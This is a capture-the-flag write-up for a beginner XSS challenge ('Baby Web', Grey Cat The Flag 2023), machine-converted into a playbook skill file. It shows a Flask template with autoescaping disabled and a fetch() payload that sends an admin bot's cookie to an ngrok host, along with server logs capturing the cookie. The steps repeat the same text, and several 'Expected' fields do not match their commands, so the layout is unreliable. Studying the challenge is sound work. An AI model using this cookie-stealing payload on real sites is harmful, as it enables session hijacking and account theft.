---
id: challenge-baby-web-1a1f3f
name: Baby Web
description: 152 solves / 50 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [baby web, xss, grey cat the flag 2023 qualifiers, baby, web]
tools: [python, file]
artifacts: [.zip, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-a8afbcd42a8a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Baby Web

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-a8afbcd42a8a.json` (`TECH-7EA844CA03CBDEB4`)
**Source validation:** `imported`

## When to use

- Baby Web
- xss
- Grey Cat The Flag 2023 Qualifiers

## Steps

### 1. Enumeration

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:18:31(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:18:31(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: adminbot.py
  inflating: constants.py
  inflating: dockerfile
 extracting: requirements.txt
  inflating: server.py
  inflating: templates/base.html
  inflating: templates/index.html
  inflating: templates/ticket.html
```

**Expected:** {% extends 'base.html' %} {% block content %} This is your admin ticket content {% autoescape false %} {{ message }} {% endautoescape %} {% endblock %}

### 2. Enumeration (command 2)

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```python
BASE_URL = "http://localhost:5000/"

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == "GET":
        return render_template('index.html')
    
    message = request.form.get('message')
    if len(message) == 0:
        flash("Please enter a message")
        return render_template('index.html')

    link = f"/ticket?message={quote(message)}"

    # Admin vists the link here
    visit(BASE_URL, f"{BASE_URL}{link}")

    return redirect(link)
```

**Expected:** {% extends 'base.html' %} {% block content %} This is your admin ticket content {% autoescape false %} {{ message }} {% endautoescape %} {% endblock %}

### 3. Enumeration (command 3)

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```python
@app.route('/ticket', methods=['GET'])
def ticket_display():
    message = request.args.get('message')
    return render_template('ticket.html', message=message)
```

**Expected:** {% extends 'base.html' %} {% block content %} This is your admin ticket content {% autoescape false %} {{ message }} {% endautoescape %} {% endblock %}

### 4. Exploitation

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:50:04(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)] └> ngrok http 80 [...] Forwarding https://d347-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

### 5. Exploitation (command 2)

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG> Documented artifact: fetch(`https://d347-{Redacted}.ngrok-free.app/?c=${document.cookie}`);

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)] └> ngrok http 80 [...] Forwarding https://d347-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

### 6. Exploitation (command 3)

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:50:04(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [19/May/2023 23:08:45] "GET /?c= HTTP/1.1" 200 -
127.0.0.1 - - [19/May/2023 23:08:45] "GET /?c=flag=<REDACTED_FLAG> HTTP/1.1" 200 -
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)] └> ngrok http 80 [...] Forwarding https://d347-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

## Placeholders to review

`HKT`, `BASE_URL`, `GET`, `POST`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
